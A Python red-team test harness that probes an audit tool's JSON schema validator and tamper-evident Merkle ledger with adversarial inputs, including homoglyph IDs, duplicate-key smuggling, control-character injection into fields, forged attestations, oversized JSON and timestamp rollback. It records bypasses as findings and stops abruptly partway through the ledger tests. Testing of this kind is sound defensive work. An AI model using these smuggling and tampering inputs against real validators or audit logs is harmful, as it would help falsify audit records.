#!/usr/bin/python3 -I
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Wargame — Round 1 (HearthAudit v1 / Session 18).

Exercises ALL 7 attack surfaces against live HearthAudit v1 modules without
modifying anything under HearthAV/ and without executing any untrusted code.
All synthetic hosts/IPs follow RFC 2606 (*.example) and RFC 5737 (TEST-NET).

Usage:
    python3 research/auditing-methods/redteam/wargame_r1.py --out /out/r1_results.json
"""
from __future__ import annotations

import argparse
from collections import Counter
import copy
import datetime as _dt
import hashlib
import json
import math
import os
from pathlib import Path
import random
import subprocess
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
TOOLS_DIR = REPO_ROOT / "HearthAV" / "tools"
CLI_PATH = TOOLS_DIR / "hearthaudit.py"
CORPUS_PATH = REPO_ROOT / "research" / "auditing-methods" / "corpus" / "am1_auditing_corpus.json"

if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

from audit_lab import ledger, meta_audit, probes_safety_ux, runner, schema, stats  # noqa: E402
from arch import cirs_router  # noqa: E402

_HEX_LOWER = "a" * 64
_HEX_ALT = "b" * 64


def _cp95_two(k: int, n: int) -> list[float]:
    if n <= 0:
        return [0.0, 1.0]
    lo, hi = stats.clopper_pearson_ci(k, n, alpha=0.05, one_sided=False)
    return [round(lo, 6), round(hi, 6)]


def _cp95_upper(k: int, n: int) -> float:
    if n <= 0:
        return 1.0
    _, hi = stats.clopper_pearson_ci(k, n, alpha=0.05, one_sided=True)
    return round(hi, 6)


def _valid_entry(
    mid: str,
    cat_map: dict[str, dict[str, Any]],
    *,
    value: float = 1.0,
    ci_low: float | None = None,
    ci_high: float | None = None,
    epistemic_u: float = 0.05,
    sample_size: int = 100,
    target_pass: bool = True,
    veto_pass: bool = True,
    oracle_trust_boundary: str | None = None,
    external_study_attestation: dict[str, Any] | None = None,
) -> dict[str, Any]:
    m = cat_map[mid]
    lo = value if ci_low is None else ci_low
    hi = value if ci_high is None else ci_high
    entry: dict[str, Any] = {
        "id": mid,
        "domain_id": m["domain_id"],
        "oracle_id": f"rt1_oracle_{mid.lower()}",
        "oracle_trust_boundary": oracle_trust_boundary or m["oracle_trust_boundary"],
        "falsifier_h0": m["null_hypothesis"],
        "sample_size": sample_size,
        "value": value,
        "ci_low": lo,
        "ci_high": hi,
        "epistemic_u": epistemic_u,
        "is_veto": m["is_veto"],
        "target_pass": target_pass,
        "veto_pass": veto_pass,
        "reproducibility_hash": hashlib.sha256(f"rt1-{mid}".encode()).hexdigest(),
    }
    if external_study_attestation is not None:
        entry["external_study_attestation"] = external_study_attestation
    return entry


def _wrap_bundle(bid: str, entries: list[dict[str, Any]]) -> dict[str, Any]:
    return {
        "schema_version": 1,
        "bundle_id": bid,
        "reproducibility_hash": hashlib.sha256(bid.encode()).hexdigest(),
        "metrics": entries,
    }


def _record_finding(
    findings: list[dict[str, Any]],
    finding_id: str,
    finding_class: str,
    severity: str,
    surface: str,
    detail: str,
) -> None:
    findings.append({
        "id": finding_id,
        "class": finding_class,
        "severity": severity,
        "surface": surface,
        "detail": detail,
    })


# ---------------------------------------------------------------------------
# Surface 1: Axiom A1-A10 & schema.py Evasion
# ---------------------------------------------------------------------------
def run_surface1(catalog: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    cat_map = {m["id"]: m for m in catalog["metrics"]}
    adv_cases: list[dict[str, Any]] = []
    ctrl_cases: list[dict[str, Any]] = []

    def check_adv(cid: str, label: str, fn) -> None:
        caught, note = fn()
        adv_cases.append({"id": cid, "label": label, "caught": bool(caught), "note": note})

    def check_ctrl(cid: str, label: str, fn) -> None:
        accepted, note = fn()
        ctrl_cases.append({"id": cid, "label": label, "accepted": bool(accepted), "note": note})

    # 1. Unicode homoglyph metric ID (Cyrillic A and M in "АМ-38")
    def s1_homoglyph():
        e = _valid_entry("AM-38", cat_map)
        e["id"] = "\u0410\u041c-38"
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-homo", [e]), catalog)
        return bool(errs), f"errs={len(errs)}: {errs[:1]}"

    # 2. Duplicate JSON keys (last-key-wins smuggling via read_bounded_json)
    def s1_dup_keys():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "dup.json"
            p.write_text(
                '{"bundle_id":"rt1-dup","reproducibility_hash":"' + _HEX_LOWER + '","metrics":[{'
                '"id":"AM-57","domain_id":"D10","oracle_id":"o","oracle_trust_boundary":"output_byte_verifier_oracle",'
                '"falsifier_h0":"h","sample_size":10,"value":5.0,"value":0.0,"ci_low":0.0,"ci_high":0.0,'
                '"epistemic_u":0.05,"is_veto":true,"target_pass":true,"veto_pass":false,"veto_pass":true,'
                '"reproducibility_hash":"' + _HEX_ALT + '"}]}',
                encoding="utf-8",
            )
            try:
                loaded = schema.read_bounded_json(p)
                errs = schema.validate_evidence_bundle(loaded, catalog)
                if not errs:
                    _record_finding(
                        findings, "RC1-01", "duplicate_json_key_smuggling", "HIGH", "S1",
                        "read_bounded_json/parse_bounded_json_text silently accepts duplicate JSON keys (last-key-wins).",
                    )
                    return False, "BYPASSED: duplicate keys accepted with 0 schema errors"
                return True, f"schema errs={errs[:1]}"
            except ValueError as exc:
                return True, f"rejected by parser: {exc}"

    # 3. Float edge case: 1e309 overflow to inf (bypass parse_constant?)
    def s1_float_overflow():
        try:
            parsed = schema.parse_bounded_json_text('{"x": 1e309}')
            e = _valid_entry("AM-38", cat_map, value=parsed["x"], ci_low=parsed["x"], ci_high=parsed["x"])
            errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-ovf", [e]), catalog)
            if not math.isfinite(parsed["x"]):
                _record_finding(
                    findings, "RC1-02", "json_float_overflow_bypass", "MEDIUM", "S1",
                    "parse_bounded_json_text allows 1e309 -> float('inf') because parse_constant does not fire on exponent overflow; bundle validation still catches inf.",
                )
            return bool(errs), f"parser_allowed_inf={not math.isfinite(parsed['x'])}, bundle_errs={len(errs)}"
        except ValueError as exc:
            return True, f"rejected by parser: {exc}"

    # 4. NaN literal rejected
    def s1_nan_literal():
        try:
            schema.parse_bounded_json_text('{"value": NaN}')
            return False, "BYPASSED: NaN parsed"
        except ValueError as exc:
            return True, str(exc)

    # 5. Infinity literal rejected
    def s1_inf_literal():
        try:
            schema.parse_bounded_json_text('{"value": Infinity}')
            return False, "BYPASSED: Infinity parsed"
        except ValueError as exc:
            return True, str(exc)

    # 6. -0.0 and subnormal on exact_zero veto metric AM-57
    def s1_negzero_subnormal():
        e_sub = _valid_entry("AM-57", cat_map, value=5e-324, ci_low=0.0, ci_high=5e-324, veto_pass=True)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-sub", [e_sub]), catalog)
        return bool(errs), f"subnormal_5e-324_errs={len(errs)}: {errs[:1]}"

    # 7. AM-13 veto_pass=True contradiction (NOT in _EXACT_NUMERIC_VETO_FLOORS!)
    def s1_am13_contradiction():
        e = _valid_entry("AM-13", cat_map, value=0.99, ci_low=0.98, ci_high=1.0, veto_pass=True)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-am13", [e]), catalog)
        if not errs:
            _record_finding(
                findings, "RC1-03", "missing_veto_floor_contradiction_check", "HIGH", "S1",
                "AM-13 (veto metric) with value=0.99, ci_high=1.0, veto_pass=True passes schema validation because AM-13 is missing from _EXACT_NUMERIC_VETO_FLOORS.",
            )
            return False, "BYPASSED: AM-13 veto_pass=True with value=0.99 accepted"
        return True, f"errs={errs[:1]}"

    # 8. AM-57, AM-58, AM-59 veto_pass=True contradiction (exact_zero check)
    def s1_am57_59_contradiction():
        bypasses = []
        for mid in ("AM-57", "AM-58", "AM-59"):
            e = _valid_entry(mid, cat_map, value=1.0, ci_low=0.0, ci_high=1.0, veto_pass=True)
            errs = schema.validate_evidence_bundle(_wrap_bundle(f"rt1-s1-{mid}", [e]), catalog)
            if not errs:
                bypasses.append(mid)
        return len(bypasses) == 0, f"bypasses={bypasses}"

    # 9. Forged external_study_attestation: whitespace-only reviewer
    def s1_att_ws_reviewer():
        att = {
            "study_id": "EXT-2026-01",
            "method": "field-study",
            "completed_date": "2026-12-01",
            "reviewer": "   \t  ",
            "artifact_sha256": _HEX_LOWER,
        }
        e = _valid_entry("AM-53", cat_map, epistemic_u=0.10, external_study_attestation=att)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-att-ws", [e]), catalog)
        return bool(errs), f"errs={len(errs)}: {errs[:1]}"

    # 10. Forged external_study_attestation: non-date completed_date
    def s1_att_bad_date():
        att = {
            "study_id": "EXT-2026-02",
            "method": "field-study",
            "completed_date": "not-a-date",
            "reviewer": "Dr. Alice Example",
            "artifact_sha256": _HEX_LOWER,
        }
        e = _valid_entry("AM-53", cat_map, epistemic_u=0.10, external_study_attestation=att)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-att-date", [e]), catalog)
        if not errs:
            _record_finding(
                findings, "RC1-04", "weak_attestation_validation", "HIGH", "S1",
                "_has_valid_external_attestation accepts completed_date='not-a-date' (no ISO-8601 date validation).",
            )
            return False, "BYPASSED: completed_date='not-a-date' accepted"
        return True, f"errs={errs[:1]}"

    # 11. Forged external_study_attestation: uppercase hex SHA-256
    def s1_att_upper_sha():
        att = {
            "study_id": "EXT-2026-03",
            "method": "field-study",
            "completed_date": "2026-12-01",
            "reviewer": "Dr. Alice Example",
            "artifact_sha256": "A" * 64,
        }
        e = _valid_entry("AM-53", cat_map, epistemic_u=0.10, external_study_attestation=att)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-att-usha", [e]), catalog)
        if not errs:
            _record_finding(
                findings, "RC1-05", "uppercase_attestation_sha", "LOW", "S1",
                "_is_hex64 in schema.py accepts uppercase hex artifact_sha256, inconsistent with lowercase-only _LOWER_HEX in ledger.py.",
            )
            return False, "BYPASSED: uppercase 64-hex artifact_sha256 accepted"
        return True, f"errs={errs[:1]}"

    # 12. Forged external_study_attestation: short hex SHA-256
    def s1_att_short_sha():
        att = {
            "study_id": "EXT-2026-04",
            "method": "field-study",
            "completed_date": "2026-12-01",
            "reviewer": "Dr. Alice Example",
            "artifact_sha256": "deadbeef",
        }
        e = _valid_entry("AM-53", cat_map, epistemic_u=0.10, external_study_attestation=att)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-att-ssha", [e]), catalog)
        return bool(errs), f"errs={len(errs)}: {errs[:1]}"

    # 13. Symlinked bundle path
    def s1_symlink_bundle():
        with tempfile.TemporaryDirectory() as td:
            real = Path(td) / "real.json"
            sym = Path(td) / "sym.json"
            real.write_text("{}", encoding="utf-8")
            sym.symlink_to(real)
            try:
                schema.read_bounded_json(sym)
                return False, "BYPASSED: symlink followed"
            except (OSError, ValueError) as exc:
                return True, f"rejected: {type(exc).__name__}"

    # 14. Symlinked catalog path
    def s1_symlink_catalog():
        with tempfile.TemporaryDirectory() as td:
            sym = Path(td) / "cat_sym.json"
            sym.symlink_to(schema.CATALOG_PATH)
            try:
                schema.load_catalog(sym)
                return False, "BYPASSED: catalog symlink followed"
            except (OSError, ValueError) as exc:
                return True, f"rejected: {type(exc).__name__}"

    # 15. FIFO / non-regular file path
    def s1_fifo():
        with tempfile.TemporaryDirectory() as td:
            fifo = Path(td) / "pipe.json"
            os.mkfifo(fifo)
            try:
                schema.read_bounded_json(fifo)
                return False, "BYPASSED: FIFO read"
            except (OSError, ValueError) as exc:
                return True, f"rejected: {type(exc).__name__}"

    # 16. >32-level deeply nested JSON DoS
    def s1_deep_json():
        deep = "[" * 40 + "0" + "]" * 40
        try:
            schema.parse_bounded_json_text(deep, max_depth=32)
            return False, "BYPASSED: depth 40 accepted"
        except ValueError as exc:
            return True, str(exc)

    # 17. Oversized >4 MiB JSON DoS
    def s1_oversized_json():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "huge.json"
            p.write_bytes(b'{"pad":"' + b"x" * (4 * 1024 * 1024 + 128) + b'"}')
            try:
                schema.read_bounded_json(p)
                return False, "BYPASSED: >4MiB accepted"
            except ValueError as exc:
                return True, str(exc)

    # 18. Hiding sample_size > 0 & veto_pass=True contradiction behind epistemic_u=1.0
    def s1_hide_pos_n_behind_u1():
        e = _valid_entry("AM-57", cat_map, sample_size=50, value=9.0, ci_low=5.0, ci_high=12.0, epistemic_u=1.0, veto_pass=True)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-u1-hide", [e]), catalog)
        if not errs:
            _record_finding(
                findings, "RC1-06", "epistemic_u1_masks_contradiction", "HIGH", "S1",
                "Setting epistemic_u=1.0 with sample_size=50, value=9.0, veto_pass=True on exact_zero veto metric AM-57 completely bypasses _check_veto_contradiction (guarded by u < 1.0).",
            )
            return False, "BYPASSED: sample_size=50, value=9.0, u=1.0, veto_pass=True accepted"
        return True, f"errs={errs[:1]}"

    # 19. Hiding veto_pass=False behind epistemic_u=1.0
    def s1_hide_veto_false_behind_u1():
        e = _valid_entry("AM-57", cat_map, sample_size=10, value=1.0, ci_low=1.0, ci_high=1.0, epistemic_u=1.0, veto_pass=False)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-u1-vf", [e]), catalog)
        return bool(errs), f"errs={len(errs)}: {errs[:1]}"

    # 20. domain_id spoofing
    def s1_domain_spoof():
        e = _valid_entry("AM-57", cat_map)
        e["domain_id"] = "D1"
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-dom", [e]), catalog)
        return bool(errs), f"errs={len(errs)}: {errs[:1]}"

    # 21. is_veto spoofing
    def s1_is_veto_spoof():
        e = _valid_entry("AM-57", cat_map)
        e["is_veto"] = False
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-isveto", [e]), catalog)
        return bool(errs), f"errs={len(errs)}: {errs[:1]}"

    # 22. Leading/trailing newline/control smuggling in bundle_id and reproducibility_hash
    def s1_ctrl_bundle_id():
        b = _wrap_bundle("rt1-s1-ctrl\r\nINJECTED", [_valid_entry("AM-38", cat_map)])
        b["bundle_id"] = "\nrt1-clean\t"
        b["reproducibility_hash"] = "not-a-hex-hash\r\n"
        errs = schema.validate_evidence_bundle(b, catalog)
        if not errs:
            _record_finding(
                findings, "RC1-07", "strip_allows_outer_ctrl_chars", "MEDIUM", "S1",
                "_is_clean_ascii_str calls .strip() before checking ASCII printables, so bundle_id='\\nrt1-clean\\t' and non-hex reproducibility_hash='not-a-hex-hash\\r\\n' pass schema validation.",
            )
            return False, "BYPASSED: leading/trailing control chars & non-hex reproducibility_hash accepted"
        return True, f"errs={errs[:1]}"

    # 23. Unallowlisted oracle_trust_boundary
    def s1_fake_boundary():
        e = _valid_entry("AM-38", cat_map, oracle_trust_boundary="completely_made_up_oracle", epistemic_u=0.01)
        errs = schema.validate_evidence_bundle(_wrap_bundle("rt1-s1-bnd", [e]), catalog)
        if not errs:
            _record_finding(
                findings, "RC1-08", "unvalidated_oracle_trust_boundary", "MEDIUM", "S1",
                "oracle_trust_boundary accepts arbitrary printable ASCII instead of verifying catalog match or known allowlist.",
            )
            return False, "BYPASSED: arbitrary oracle_trust_boundary accepted"
        return True, f"errs={errs[:1]}"

    check_adv("s1_01_homoglyph_id", "Cyrillic homoglyph metric ID", s1_homoglyph)
    check_adv("s1_02_duplicate_json_keys", "Duplicate JSON keys (last-key-wins)", s1_dup_keys)
    check_adv("s1_03_float_overflow_1e309", "Float overflow 1e309 in JSON", s1_float_overflow)
    check_adv("s1_04_nan_literal", "NaN JSON constant", s1_nan_literal)
    check_adv("s1_05_inf_literal", "Infinity JSON constant", s1_inf_literal)
    check_adv("s1_06_subnormal_exact_zero", "Subnormal 5e-324 on exact_zero AM-57", s1_negzero_subnormal)
    check_adv("s1_07_am13_veto_contradiction", "AM-13 veto_pass=True contradiction", s1_am13_contradiction)
    check_adv("s1_08_am57_59_contradiction", "AM-57/58/59 veto_pass=True contradiction", s1_am57_59_contradiction)
    check_adv("s1_09_att_ws_reviewer", "Attestation whitespace-only reviewer", s1_att_ws_reviewer)
    check_adv("s1_10_att_bad_date", "Attestation completed_date='not-a-date'", s1_att_bad_date)
    check_adv("s1_11_att_upper_sha", "Attestation uppercase SHA-256", s1_att_upper_sha)
    check_adv("s1_12_att_short_sha", "Attestation short SHA-256", s1_att_short_sha)
    check_adv("s1_13_symlink_bundle", "Symlinked bundle path", s1_symlink_bundle)
    check_adv("s1_14_symlink_catalog", "Symlinked catalog path", s1_symlink_catalog)
    check_adv("s1_15_fifo_file", "FIFO / non-regular JSON path", s1_fifo)
    check_adv("s1_16_deep_nesting", ">32-level nested JSON DoS", s1_deep_json)
    check_adv("s1_17_oversized_4mib", ">4 MiB JSON DoS", s1_oversized_json)
    check_adv("s1_18_hide_pos_n_u1", "Hide sample_size=50, value=9.0 behind u=1.0", s1_hide_pos_n_behind_u1)
    check_adv("s1_19_hide_veto_false_u1", "Hide veto_pass=False behind u=1.0", s1_hide_veto_false_behind_u1)
    check_adv("s1_20_domain_spoof", "Spoofed domain_id", s1_domain_spoof)
    check_adv("s1_21_is_veto_spoof", "Spoofed is_veto=False", s1_is_veto_spoof)
    check_adv("s1_22_outer_ctrl_and_nonhex_repro", "Outer CR/LF/TAB in bundle_id & non-hex repro_hash", s1_ctrl_bundle_id)
    check_adv("s1_23_fake_oracle_boundary", "Unallowlisted oracle_trust_boundary", s1_fake_boundary)

    # 4 Valid controls
    check_ctrl("s1_c1_valid_exact_zero", "Valid AM-57 exact zero", lambda: (
        not schema.validate_evidence_bundle(_wrap_bundle("rt1-c1", [_valid_entry("AM-57", cat_map, value=0.0, ci_low=0.0, ci_high=0.0)]), catalog),
        "clean AM-57",
    ))
    check_ctrl("s1_c2_valid_unmeasured", "Valid unmeasured AM-53 (u=1.0, n=0)", lambda: (
        not schema.validate_evidence_bundle(_wrap_bundle("rt1-c2", [_valid_entry("AM-53", cat_map, sample_size=0, value=0.0, ci_low=0.0, ci_high=0.0, epistemic_u=1.0, target_pass=False, veto_pass=True)]), catalog),
        "unmeasured external",
    ))
    check_ctrl("s1_c3_valid_attested_ext", "Valid attested AM-53", lambda: (
        not schema.validate_evidence_bundle(_wrap_bundle("rt1-c3", [_valid_entry("AM-53", cat_map, epistemic_u=0.10, external_study_attestation={
            "study_id": "STUDY-2026-R1",
            "method": "randomized-elder-diary-study",
            "completed_date": "2026-11-15",
            "reviewer": "Dr. Bob Example",
            "artifact_sha256": _HEX_LOWER,
        })]), catalog),
        "attested external",
    ))
    check_ctrl("s1_c4_valid_am08_point_zero_pos_ci", "Valid AM-08 k=0 with positive CP upper CI", lambda: (
        not schema.validate_evidence_bundle(_wrap_bundle("rt1-c4", [_valid_entry("AM-08", cat_map, value=0.0, ci_low=0.0, ci_high=0.0295, veto_pass=True)]), catalog),
        "point_zero allows positive finite-sample CI",
    ))

    caught = sum(1 for c in adv_cases if c["caught"])
    fp = sum(1 for c in ctrl_cases if not c["accepted"])
    return {
        "surface": "S1_schema_axioms",
        "adv_caught": caught,
        "adv_total": len(adv_cases),
        "adv_ci95": _cp95_two(caught, len(adv_cases)),
        "ctrl_fp": fp,
        "ctrl_total": len(ctrl_cases),
        "ctrl_fp_ci95": _cp95_two(fp, len(ctrl_cases)),
        "adversarial": adv_cases,
        "controls": ctrl_cases,
    }


# ---------------------------------------------------------------------------
# Surface 2: RFC 6962 Merkle SAV-Audit Ledger Tampering
# ---------------------------------------------------------------------------
def _make_ledger_bundle(bid: str, mid: str = "AM-38", val: float = 0.95) -> dict[str, Any]:
    return {
        "bundle_id": bid,
        "reproducibility_hash": hashlib.sha256(bid.encode()).hexdigest(),
        "tier": "S1",
        "metrics": [{"id": mid, "epistemic_u": 0.05, "value": val}],
    }


def _rehash_record(rec: dict[str, Any], leaves: list[str]) -> dict[str, Any]:
    out = dict(rec)
    out.pop("entry_hash", None)
    out.pop("merkle_root", None)
    eh = ledger._entry_digest(out)
    out["entry_hash"] = eh
    out["merkle_root"] = ledger.compute_merkle_root(leaves + [eh])
    return out


def run_surface2(findings: list[dict[str, Any]]) -> dict[str, Any]:
    adv_cases: list[dict[str, Any]] = []
    ctrl_cases: list[dict[str, Any]] = []

    def check_adv(cid: str, label: str, fn) -> None:
        caught, note = fn()
        adv_cases.append({"id": cid, "label": label, "caught": bool(caught), "note": note})

    def check_ctrl(cid: str, label: str, fn) -> None:
        ok, note = fn()
        ctrl_cases.append({"id": cid, "label": label, "accepted": bool(ok), "note": note})

    # 1. Second-preimage / internal-node-as-leaf attack (verify 0x00 vs 0x01 domain separation)
    def s2_second_preimage():
        h_a = hashlib.sha256(b"\x00leaf-alpha").digest()
        h_b = hashlib.sha256(b"\x00leaf-beta").digest()
        root_two = ledger.compute_merkle_root(["leaf-alpha", "leaf-beta"])
        # Try passing raw H(0x01 || h_a || h_b) bytes-as-string? Compare raw digest directly:
        expected_node = hashlib.sha256(b"\x01" + h_a + h_b).hexdigest()
        # Craft leaf whose 0x00-prefixed hash would have to equal H(0x01 || h_a || h_b)
        fake_leaf_root = ledger.compute_merkle_root([(b"\x01" + h_a + h_b).decode("latin1")])
        separated = (root_two == expected_node) and (root_two != fake_leaf_root)
        return separated, f"domain_sep_ok={separated}"

    # 2. Odd-leaf Merkle duplication spoof (CVE-2012-2459 style)
    def s2_odd_leaf_dup():
        r3 = ledger.compute_merkle_root(["e0", "e1", "e2"])
        r4 = ledger.compute_merkle_root(["e0", "e1", "e2", "e2"])
        if r3 == r4:
            _record_finding(
                findings, "RC1-09", "merkle_odd_leaf_duplication", "MEDIUM", "S2",
                "compute_merkle_root duplicates odd nodes (CVE-2012-2459 pattern): root([e0,e1,e2]) == root([e0,e1,e2,e2]) instead of RFC 6962 promotion.",
            )
            return False, "BYPASSED: compute_merkle_root([A,B,C]) == compute_merkle_root([A,B,C,C])"
        return True, "odd-leaf promoted without collision"

    # 3. Timestamp rollback (ts_utc[1] < ts_utc[0]) with valid chain/hashes
    def s2_ts_rollback():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "rb.jsonl"
            e0 = ledger.append_entry(p, _make_ledger_bundle("rb-0"), git_sha="1111")
            e1 = ledger.append_entry(p, _make_ledger_bundle("rb-1"), git_sha="2222")
            r0 = dict(e0)
            r0["ts_utc"] = "2026-12-28T12:00:00Z"
            r0 = _rehash_record(r0, [])
            r1 = dict(e1)
            r1["ts_utc"] = "2020-01-01T00:00:00Z"
            r1["prev_hash"] = r0["entry_hash"]
            r1 = _rehash_record(r1, [r0["entry_hash"]])
            p.write_text(json.dumps(r0) + "\n" + json.dumps(r1) + "\n", encoding="utf-8")
            res = ledger.verify_ledger(p)
            if res["valid"]:
                _record_finding(
                    findings, "RC1-10", "ledger_timestamp_rollback", "HIGH", "S2",
                    "verify_ledger accepts strictly decreasing ts_utc (2026-12-28 -> 2020-01-01) and non-ISO timestamps.",
                )
                return False, "BYPASSED: timestamp rollback accepted"
            return True, f"errors={res['errors']}"

    # 4. metrics_snapshot injection of NaN/Inf/bool/out-of-range
    def s2_snapshot_injection():
        with tempfile.TemporaryDirectory() as td:
            p_nan = Path(td) / "nan.jsonl"
            p_bool = Path(td) / "bool.jsonl"
            p_oor = Path(td) / "oor.jsonl"
            e0 = ledger.append_entry(p_nan, _make_ledger_bundle("snap-0"), git_sha="1111")
            # NaN
            p_nan.write_text(json.dumps(e0).replace("0.95", "NaN") + "\n", encoding="utf-8")
            nan_rej = not ledger.verify_ledger(p_nan)["valid"]
            # bool
            rb = dict(e0)
            rb["metrics_snapshot"] = {"AM-38": True}
            rb = _rehash_record(rb, [])
            p_bool.write_text(json.dumps(rb) + "\n", encoding="utf-8")
            bool_rej = not ledger.verify_ledger(p_bool)["valid"]
            # out-of-range value disables sav_audit_status regression detector!
            ledger.append_entry(p_oor, _make_ledger_bundle("oor-0", val=0.95), git_sha="1")
            ledger.append_entry(p_oor, _make_ledger_bundle("oor-1", val=1.05), git_sha="2")
            ledger.append_entry(p_oor, _make_ledger_bundle("oor-2", val=0.10), git_sha="3")
            st = ledger.sav_audit_status(p_oor)
            oor_blinded = st["metrics"]["AM-38"]["status"] == "skipped_non_unit_scale"
            if oor_blinded:
                _record_finding(
                    findings, "RC1-11", "sav_audit_range_blinding", "MEDIUM", "S2",
                    "A single out-of-[0,1] value (1.05) in metrics_snapshot forces sav_audit_status to skip sequential regression monitoring for the entire metric history.",
                )
            ok = nan_rej and bool_rej and (not oor_blinded)
            return ok, f"nan_rej={nan_rej}, bool_rej={bool_rej}, oor_blinded={oor_blinded}"

    # 5. Uppercase hex prev_hash / entry_hash / merkle_root
    def s2_upper_hex():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "up.jsonl"
            e0 = ledger.append_entry(p, _make_ledger_bundle("up-0"), git_sha="abcd")
            for field in ("prev_hash", "entry_hash", "merkle_root"):
                mut = dict(e0)
                if field == "prev_hash":
                    mut[field] = "A" * 64
                else:
                    mut[field] = mut[field].upper()
                p.write_text(json.dumps(mut) + "\n", encoding="utf-8")
                if ledger.verify_ledger(p)["valid"]:
                    return False, f"BYPASSED: uppercase {field} accepted"
            return True, "all uppercase hex fields rejected"

    # 6. Trailing garbage bytes
    def s2_trailing_garbage():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "garb.jsonl"
            ledger.append_entry(p, _make_ledger_bundle("g-0"), git_sha="1")
            p.write_bytes(p.read_bytes() + b"GARBAGE_TAIL\n")
            res = ledger.verify_ledger(p)
            return not res["valid"], f"valid={res['valid']}, errs={len(res['errors'])}"

    # 7. Truncated final line
    def s2_truncated_tail():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "trunc.jsonl"
            ledger.append_entry(p, _make_ledger_bundle("t-0"), git_sha="1")
            raw = p.read_bytes()
            p.write_bytes(raw[: len(raw) // 2])
            res = ledger.verify_ledger(p)
            return not res["valid"], f"valid={res['valid']}, errs={len(res['errors'])}"

    # 8. Blank line injection
    def s2_blank_line():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "blank.jsonl"
            ledger.append_entry(p, _make_ledger_bundle("b-0"), git_sha="1")
            ledger.append_entry(p, _make_ledger_bundle("b-1"), git_sha="2")
            lines = p.read_text(encoding="utf-8").splitlines()
            p.write_text(lines[0] + "\n   \n" + lines[1] + "\n", encoding="utf-8")
            res = ledger.verify_ledger(p)
            return not res["valid"], f"valid={res['valid']}, errs={len(res['errors'])}"

    # 9. Symlinked ledger path (verify + append)
    def s2_symlink_ledger():
        with tempfile.TemporaryDirectory() as td:
            real = Path(td) / "real.jsonl"
            sym = Path(td) / "sym.jsonl"
            ledger.append_entry(real, _make_ledger_bundle("s-0"), git_sha="1")
            sym.symlink_to(real)
            vr = ledger.verify_ledger(sym)
            try:
                ledger.append_entry(sym, _make_ledger_bundle("s-1"), git_sha="2")
                app_blocked = False
            except ValueError:
                app_blocked = True
            return (not vr["valid"]) and app_blocked, f"verify_blocked={not vr['valid']}, append_blocked={app_blocked}"

    # 10. Slow-boil gradual drift (0.95 -> 0.85 over 40 steps, then hold 0.85)
    def s2_slow_boil():
        ramp = [0.95 - 0.10 * (i / 39.0) for i in range(40)] + [0.85] * 40
        det = stats.sequential_regression_edetector(ramp, baseline_mu0=0.95)
        if not det["alarm_triggered"]:
            _record_finding(
                findings, "RC1-12", "slow_boil_drift_miss", "MEDIUM", "S2",
                f"sequential_regression_edetector missed 0.95->0.85 slow-boil drift over 80 steps (max_e={det['max_e']:.3f}).",
            )
        return bool(det["alarm_triggered"]), f"alarm={det['alarm_triggered']}, max_e={det['max_e']:.3f}, stop_t={det['stopping_time']}"

    # 11. Duplicate JSON keys inside a ledger record
    def s2_dup_key_ledger():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "dup.jsonl"
            e0 = ledger.append_entry(p, _make_ledger_bundle("d-0"), git_sha="1")
            line = p.read_text(encoding="utf-8").strip()
            smuggled = line.replace('"tier":"S1"', '"tier":"SPOOFED","tier":"S1"', 1)
            p.write_text(smuggled + "\n", encoding="utf-8")
            res = ledger.verify_ledger(p)
            if res["valid"]:
                _record_finding(
                    findings, "RC1-24", "ledger_dup_json_key_smuggling", "HIGH", "S2",
                    "verify_ledger parses JSONL lines with schema.parse_bounded_json_text, accepting duplicate JSON keys (e.g. '\"tier\":\"SPOOFED\",\"tier\":\"S1\"') with valid=True.",
                )
                return False, "BYPASSED: duplicate JSON key in ledger line accepted"
            return True, f"errs={res['errors']}"

    # 12. append_entry skips schema validation when called as Python API
    def s2_api_skip_schema():
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "api.jsonl"
            bad_bundle = {
                "bundle_id": "bad\ncontrol",
                "reproducibility_hash": "not-hex",
                "tier": "",
                "metrics": [{"id": "NONEXISTENT-99", "epistemic_u": 0.0, "value": 999.0}],
            }
            try:
                ledger.append_entry(p, bad_bundle, git_sha="evil")
                vr = ledger.verify_ledger(p)
                if vr["valid"]:
                    _record_finding(
                        findings, "RC1-13", "ledger_api_missing_schema_check", "MEDIUM", "S2",
                        "ledger.append_entry accepts invalid bundle_id with control chars, non-hex reproducibility_hash, empty tier, and unknown metric ID when called via Python API.",
                    )
                    return False, "BYPASSED: unvalidated bundle appended and verified valid"
            except ValueError as exc:
                return True, f"rejected: {exc}"
            return True, "rejected by verify_ledger"

    check_adv("s2_01_second_preimage", "Merkle 0x00/0x01 domain separation", s2_second_preimage)
    check_adv("s2_02_odd_leaf_duplication", "Odd-leaf Merkle duplication spoof", s2_odd_leaf_dup)
    check_adv("s2_03_timestamp_rollback", "Timestamp rollback (2026 -> 2020)", s2_ts_rollback)
    check_adv("s2_04_snapshot_injection", "metrics_snapshot NaN/bool/out-of-range blinding", s2_snapshot_injection)
    check_adv("s2_05_uppercase_hex", "Uppercase hex prev/entry/merkle hashes", s2_upper_hex)
